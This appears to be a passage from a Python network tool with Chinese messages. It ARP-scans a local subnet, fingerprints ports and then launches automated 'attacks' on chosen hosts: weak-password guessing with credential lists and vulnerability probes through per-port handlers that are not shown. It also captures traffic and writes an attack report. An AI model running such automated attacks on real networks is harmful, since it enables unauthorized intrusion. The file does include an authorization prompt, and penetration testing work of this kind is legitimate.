                handler = ATTACK_HANDLERS.get(port)
                print(f"  [{step}/{total_steps}] {ip}:{port} {service} → {action} ... ",
                      end="", flush=True)
                started = time.time()
                try:
                    if not handler:
                        ok, detail = False, "未实现该端口的自动攻击处理器"
                    else:
                        ok, detail = handler(ip, port, cfg)
                except Exception as exc:
                    ok, detail = False, f"攻击处理器异常：{exc}"
                elapsed = time.time() - started
                detail = _short(detail, 1400)
                results.append({
                    "ip": ip, "port": port, "service": service, "action": action,
                    "ok": bool(ok), "detail": detail, "elapsed": elapsed,
                })
                print(f"{'成功' if ok else '未成功'} ({elapsed:.1f}s)")
                print(f"      结果：{detail}")
        succeeded = sum(1 for r in results if r["ok"])
        hosts_hit = sorted({r["ip"] for r in results if r["ok"]}, key=ip_key)
        print("\n" + "=" * 92)
        print(f"自动攻击完成：成功 {succeeded}/{len(results)} 项"
              + (f"，命中主机：{', '.join(hosts_hit)}" if hosts_hit else "，本次未命中"))
        print("=" * 92)
    finally:
        if capture:
            capture.stop()
            info = capture.analyze()
            cfg["_wireshark"] = info
            print_wireshark_summary(info)
    return results


def write_attack_report(results: list[dict], selected: list[dict], base_output: str,
                        cfg: dict) -> str:
    stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    name = f"内网_自动攻击报告_{stamp}.txt"
    base_dir = os.path.dirname(os.path.abspath(base_output)) if base_output else ""
    script_dir = os.path.dirname(os.path.abspath(__file__)) if "__file__" in globals() else os.getcwd()
    paths = []
    if base_dir:
        paths.append(os.path.join(base_dir, name))
    paths.append(os.path.join(script_dir, name))
    paths.append(os.path.join(os.getcwd(), name))

    lines = [
        "内网自动攻击报告",
        f"生成时间：{datetime.now():%Y-%m-%d %H:%M:%S}",
        f"扫描结果：{base_output}",
        f"选中靶机：{', '.join(t['ip'] for t in selected)}",
        f"凭据字典：用户名 {len(cfg.get('attack_users') or [])} 个 / 密码 {len(cfg.get('attack_passwords') or [])} 个",
        "说明：成功=本次自动探测确认未授权访问、有效弱口令或脚本报告可利用漏洞；未成功≠目标安全。",
        "",
    ]
    for r in results:
        status = "成功" if r["ok"] else "未成功"
        lines.append(f"[{status}] {r['ip']}:{r['port']} {r['service']} - {r['action']} "
                     f"({r['elapsed']:.1f}s)")
        lines.append(f"    详情：{r['detail']}")
        lines.append("")
    lines += _wireshark_report_lines(cfg.get("_wireshark"))
    succeeded = sum(1 for r in results if r["ok"])
    lines.append(f"汇总：成功 {succeeded}/{len(results)} 项")
    text = "\n".join(lines) + "\n"

    last_err = None
    for path in paths:
        try:
            os.makedirs(os.path.dirname(os.path.abspath(path)), exist_ok=True)
            with open(path, "w", encoding="utf-8") as f:
                f.write(text)
            return path
        except OSError as exc:
            last_err = exc
    raise RuntimeError(f"攻击报告保存失败：{last_err}")


def confirm_scan_scope(cfg: dict, net_descs: list[str], target_count: int) -> bool:
    """扫描前明确边界并确认授权；自动化执行需要显式 --yes。"""
    print("-" * 84)
    print(f"{TOOL_NAME} 扫描边界提醒")
    print("  * 本机能连接网络，不代表脚本能扫描该网络，也不代表已获得扫描许可。")
    print("  * auto 默认只从本机物理网卡推算本地广播域，不会发现互联网上的任意网络。")
    print("  * ARP 只适用于本机二层网络；跨路由目标取决于路由、防火墙和网络策略。")
    print("  * 端口指纹会对在线主机连接多个 TCP 端口，请确认目标范围和并发设置。")
    print(f"  本次扫描：{'；'.join(net_descs) if net_descs else '未识别到网段'}")
    print(f"  地址数量：{target_count}")
    print("-" * 84)

    if cfg.get("yes"):
        print("[i] 已通过 --yes 确认扫描授权，跳过交互确认。")
        return True
    if not cfg.get("confirm_scan", CONFIG.get("confirm_scan", True)):
        print("[i] confirm_scan=False，跳过交互确认。")
        return True

    is_tty = bool(getattr(sys.stdin, "isatty", lambda: False)())
    if not is_tty:
        print("[!] 当前为非交互终端，且未提供 --yes。")
        print("    为避免在未确认授权的情况下执行扫描，已停止。")
        print("    确认已获得扫描授权后，请在命令中加入 --yes 重新运行。")
        return False
    try:
        answer = input("确认已获得上述目标的扫描授权？输入 yes 继续，其他输入取消: ")
    except (EOFError, KeyboardInterrupt):
        print()
        return False
    if answer.strip().lower() in ("yes", "y"):
        return True
    print("已取消扫描。")
    return False


# ------------------------------------------------------------------
# 主流程
# ------------------------------------------------------------------
def run(cfg) -> int:
    print(f"{TOOL_NAME} — IPv4 内网 ARP 扫描与安全验证")
    if not ensure_admin_for_wireshark(cfg):
        return 1
    t_start = time.time()
    rounds = max(1, int(cfg["rounds"]))
    workers, engine = max(1, int(cfg["workers"])), cfg["engine"]

    ouidb = OuiDB().load(cfg.get("oui_file", ""))
    print(f"OUI 库：{ouidb.source}（{ouidb.count} 条）")

    if engine == "auto":
        engine = "sendarp" if IS_WINDOWS else "arp"
    if engine == "sendarp" and not IS_WINDOWS:
        print("[!] SendARP 仅 Windows 可用，改用 arp 缓存引擎")
        engine = "arp"
    if engine == "nmap":
        if not find_nmap():
            print("[!] 未找到 nmap 可执行文件，回退 sendarp/arp")
            engine = "sendarp" if IS_WINDOWS else "arp"
        else:
            try:
                import nmap  # noqa: F401
            except ImportError:
                print("[!] 未安装 python-nmap，回退 sendarp/arp")
                engine = "sendarp" if IS_WINDOWS else "arp"

    targets, ip_site, net_descs = resolve_targets(cfg)
    if not targets:
        print("[!] 没有可扫描的地址，退出")
        return 1
    if not confirm_scan_scope(cfg, net_descs, len(targets)):
        return 1
    # 小网络自动缩短轮次间隔，避免等太久
    interval = float(cfg["interval"])
    if len(targets) <= 1024:
        interval = min(interval, 5.0)
    print("=" * 84)
    print(f"扫描范围 : {'；'.join(net_descs) if net_descs else '未识别到网段'}")
    print(f"主机数   : {len(targets)}")
    print(f"轮次     : {rounds}   并发 : {workers}   引擎 : {engine}   "
          f"轮相隔 : {interval:.0f}s   端口指纹 : {'开' if cfg['fingerprint'] else '关'}")
    print(f"开始时间 : {datetime.now():%Y-%m-%d %H:%M:%S}")
    print("=" * 84)

    history: dict[str, dict[str, list[int]]] = defaultdict(lambda: defaultdict(list))
    target_set = set(targets)

    for r in range(1, rounds + 1):
        print(f"\n---- 第 {r}/{rounds} 轮 ----")
        t0 = time.time()
        try:
            if engine == "sendarp":
                found = scan_sendarp(targets, workers, int(cfg.get("retries", 1)))
                if not found:
                    found = {k: v for k, v in scan_arp_cache().items() if k in target_set}
            elif engine == "nmap":
                found = {}
                for desc in net_descs:
                    net = desc.split("：")[-1]
                    found.update(scan_nmap(net, cfg["nmap_args"]))
            else:
                _ping_sweep(targets, workers)
                found = {k: v for k, v in scan_arp_cache().items() if k in target_set}

            for ip, mac in found.items():
                history[ip][mac].append(r)
            print(f"本轮发现在线主机 {len(found)} 台，耗时 {time.time() - t0:.1f}s")
        except Exception as exc:
            print(f"[!] 第 {r} 轮异常：{exc}")

        if r < rounds:
            time.sleep(max(0.0, interval))

    if not history:
        print("\n[!] 所有轮次都没有采集到主机。常见原因：")
        print("    - 交换机端口隔离 / 无线客户端隔离（AP isolation），同网段互不可见")
        print("    - 目标网段跨三层（本脚本只能取同广播域设备的 MAC）")
        print("    - 本机虚拟网卡被过滤，真实网卡未连接（看上面『自动识别的扫描范围』）")

    # 端口指纹 + 全端口应答检测（区分手机/电脑/打印机，并识别假开放）
    ports_map: dict[str, set[int]] = {}
    all_port_ips: set[str] = set()
    if cfg["fingerprint"] and history:
        fp_host_workers = max(1, int(cfg.get("fp_host_workers", CONFIG["fp_host_workers"])))
        fp_port_workers = max(1, int(cfg.get("fp_port_workers", CONFIG["fp_port_workers"])))
        print(f"\n正在对 {len(history)} 台在线主机做端口指纹（主机并发 {fp_host_workers}，"
              f"每主机端口并发 {fp_port_workers}）…")
        t0 = time.time()
        ips = list(history)

        def fp_one(ip):
            return ip, fingerprint_ports(ip, cfg["fp_timeout"], fp_port_workers), \
                detect_all_port_answer(ip, cfg["fp_timeout"])

        with ThreadPoolExecutor(max_workers=min(fp_host_workers, max(1, len(ips)))) as ex:
            for ip, pts, fake in ex.map(fp_one, ips):
                if fake:
                    all_port_ips.add(ip)
                elif pts:
                    ports_map[ip] = pts
        print(f"指纹完成，耗时 {time.time() - t0:.1f}s；有开放端口 {len(ports_map)} 台，"
              f"全端口应答（指纹不可信）{len(all_port_ips)} 台")
        for ip in all_port_ips:
            print(f"  [!] {ip} 对任意端口都回成功 → 疑似代理/NAC/蜜罐，已标为「中间设备」")

    out_path = write_excel(history, rounds, "；".join(net_descs) or "auto", cfg["output"], engine,
                          ouidb, time.time() - t_start, ports_map, ip_site, all_port_ips)
    print(f"\n总耗时 {time.time() - t_start:.1f}s")
    print(f"结果文件：{out_path}")

    if history:
        rows, _, _, _ = analyze(history, rounds, ouidb, ports_map, ip_site, all_port_ips)
        print("\n在线主机一览：")
        for row in rows:
            print(f"  {row[0]:<16} {row[1]:<10} {row[2]:<18} {row[4]:<20} {row[5][:30]:<30} {row[12]}")

        # 扫描完成后：编号列出可攻击靶机 -> 选择编号 -> 自动攻击 -> 保存报告
        candidates = build_attack_targets(rows, ports_map, all_port_ips)
        print_attack_candidates(candidates)
        selected = choose_attack_targets(candidates, cfg.get("attack_targets"))
        if selected:
            results = auto_attack(selected, cfg, out_path)
            try:
                report_path = write_attack_report(results, selected, out_path, cfg)
                print(f"攻击报告：{report_path}")
            except Exception as exc:
                print(f"[!] 攻击报告保存失败：{exc}")
            open_wireshark_gui(cfg.get("_wireshark"), cfg)
        elif candidates:
            print("已跳过自动攻击。")
    return 0


def _ping_sweep(targets: list[str], workers: int):
    flag = ["-n", "1", "-w", "500"] if IS_WINDOWS else ["-c", "1", "-W", "1"]

    def one(ip):
        try:
            subprocess.run(["ping", *flag, ip], capture_output=True, timeout=5)
        except Exception:
            pass

    with ThreadPoolExecutor(max_workers=min(workers, 256)) as ex:
        list(ex.map(one, targets, chunksize=16))


# ------------------------------------------------------------------
# CLI
# ------------------------------------------------------------------
def parse_args(argv=None):
    p = argparse.ArgumentParser(
        description=f"{TOOL_NAME} — IPv4 内网扫描、设备识别、自动攻击验证与 Wireshark 抓包辅助",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter)
    p.add_argument("-s", "--subnet", default=CONFIG["subnet"],
                   help="目标网段 CIDR；auto = 只取本机物理网卡广播域；手动跨三层网段需要 --allow-offlink")
    p.add_argument("--allow-offlink", action="store_true",
                   help="显式允许扫描未完整落在本机二层广播域的手动网段（ARP 结果可能只包含网关/代理）")
    p.add_argument("-r", "--rounds", type=int, default=CONFIG["rounds"], help="扫描轮次")
    p.add_argument("-w", "--workers", type=int, default=CONFIG["workers"], help="并发线程数")
    p.add_argument("-i", "--interval", type=float, default=CONFIG["interval"], help="轮次间隔秒")
    p.add_argument("-e", "--engine", default=CONFIG["engine"], choices=["auto", "sendarp", "nmap", "arp"])
    p.add_argument("-o", "--output", default=CONFIG["output"], help="输出 xlsx 路径")
    p.add_argument("-x", "--exclude", default=CONFIG["exclude"], help="排除 IP/网段，逗号分隔")
    p.add_argument("--oui-file", default=CONFIG["oui_file"], help="指定 OUI 库文件（oui.csv/manuf）")
    p.add_argument("--update-oui", action="store_true", help="下载 IEEE 全量 OUI 库到脚本目录后退出")
    p.add_argument("--no-fingerprint", action="store_true", help="关闭端口指纹（更快，但不细分手机/电脑）")
    p.add_argument("--keep-self", action="store_true", help="不排除本机 IP")
    p.add_argument("--include-virtual", action="store_true", help="连虚拟网卡（VMware/VPN）的网段也扫")
    p.add_argument("--max-hosts", type=int, default=CONFIG["max_hosts"], help="地址上限，防误填大网段")
    p.add_argument("--retries", type=int, default=CONFIG["retries"],
                   help="每轮 ARP 补测遍数（无线丢包多时设 2~3 能抓到时隐时现的设备）")
    p.add_argument("--fp-host-workers", type=int, default=CONFIG["fp_host_workers"],
                   help="端口指纹阶段同时处理的主机数，用于限制 TCP 并发")
    p.add_argument("--fp-port-workers", type=int, default=CONFIG["fp_port_workers"],
                   help="端口指纹阶段每台主机同时探测的端口数")
    p.add_argument("--yes", action="store_true",
                   help="确认已获得目标网络扫描授权，跳过扫描前的交互确认")
    p.add_argument("--show-ifaces", action="store_true", help="只打印本机接口与自动识别的网段后退出")
    p.add_argument("--nmap-args", default=CONFIG["nmap_args"])
    p.add_argument("--attack", dest="attack_targets", default=None,
                   help="扫描后直接自动攻击的靶机编号，如 1,3-5 或 all；0=跳过；不填则交互输入")
    p.add_argument("--attack-users", default=",".join(CONFIG["attack_users"]),
                   help="弱口令探测用户名，逗号分隔")
    p.add_argument("--attack-passwords", default=",".join(CONFIG["attack_passwords"]),
                   help="弱口令探测密码，逗号分隔；留空项表示空口令")
    p.add_argument("--no-wireshark", action="store_true",
                   help="关闭攻击期间的 Wireshark/tshark 抓包与报文辅助分析")
    p.add_argument("--no-admin-prompt", action="store_true",
                   help="非管理员启动时不弹出管理员重启提示（Wireshark 抓包可能失败）")
    wire_gui = p.add_mutually_exclusive_group()
    wire_gui.add_argument("--wireshark-gui", dest="wireshark_gui", action="store_true",
                          help="攻击结束后强制用 Wireshark 图形界面打开抓包文件")
    wire_gui.add_argument("--no-wireshark-gui", dest="wireshark_gui", action="store_false",
                          help="攻击结束后不打开 Wireshark 图形界面")
    p.set_defaults(wireshark_gui=None)
    p.add_argument("--wireshark-interface", default=CONFIG["wireshark_interface"],
                   help="指定抓包网卡：tshark -D 的编号、设备名或接口名；留空按目标网段自动匹配")
    args = p.parse_args(argv)

    if args.show_ifaces:
        ifaces = list_local_interfaces(include_virtual=True)
        print(f"本机共有 {len(ifaces)} 个 IPv4 接口：")
        for i in ifaces:
            flag = "（虚拟）" if i.is_virtual else ""
            print(f"  {i.name:<24} {i.ip:<16} {i.mask:<16} 网段 {str(i.net):<20} "
                  f"网关 {i.gateway or '-':<16}{flag}")
            print(f"      描述：{i.desc}")
        real = [str(i.net) for i in list_local_interfaces(include_virtual=args.include_virtual)]
        print(f"\n默认扫描范围（跳过虚拟网卡）：{'、'.join(real) or '无'}")
        tshark = find_wireshark_tool("tshark")
        if tshark:
            wire_ifaces, wire_err = _tshark_interface_list(tshark)
            print("\nWireshark 抓包接口（--wireshark-interface 可填编号/设备名/接口名）：")
            for w in wire_ifaces:
                print(f"  {w['index']:>2}. {w['device']}  ({w['name']})")
            if wire_err:
                print(f"  [!] {wire_err}")
        else:
            print("\n[!] 未找到 tshark，Wireshark 抓包辅助功能将跳过")
        sys.exit(0)

    if args.update_oui:
        base = os.path.dirname(os.path.abspath(__file__)) if "__file__" in globals() else os.getcwd()
        update_oui(base)
        sys.exit(0)

    attack_users = [u.strip() for u in args.attack_users.split(",") if u.strip()]
    attack_passwords = [pw.strip() for pw in args.attack_passwords.split(",")]
    if not attack_users:
        attack_users = list(CONFIG["attack_users"])
    if not attack_passwords:
        attack_passwords = list(CONFIG["attack_passwords"])

    return {
        "subnet": args.subnet, "rounds": args.rounds, "workers": args.workers,
        "interval": args.interval, "engine": args.engine, "output": args.output,
        "exclude": args.exclude, "exclude_self": not args.keep_self,
        "nmap_args": args.nmap_args, "oui_file": args.oui_file,
        "fingerprint": not args.no_fingerprint, "fp_timeout": CONFIG["fp_timeout"],
        "fp_host_workers": max(1, args.fp_host_workers),
        "fp_port_workers": max(1, args.fp_port_workers),
        "include_virtual": args.include_virtual, "max_hosts": args.max_hosts,
        "retries": max(1, args.retries),
        "allow_offlink": args.allow_offlink,
        "confirm_scan": CONFIG["confirm_scan"],
        "yes": args.yes,
        "attack_targets": args.attack_targets,
        "attack_users": attack_users, "attack_passwords": attack_passwords,
        "wireshark": not args.no_wireshark,
        "admin_prompt": not args.no_admin_prompt,
        "wireshark_gui": args.wireshark_gui,
        "wireshark_interface": args.wireshark_interface,
        "wireshark_max_mb": CONFIG["wireshark_max_mb"],
    }


if __name__ == "__main__":
    try:
        sys.exit(run(parse_args()))
    except KeyboardInterrupt:
        print("\n[!] 用户中断")
        sys.exit(130)
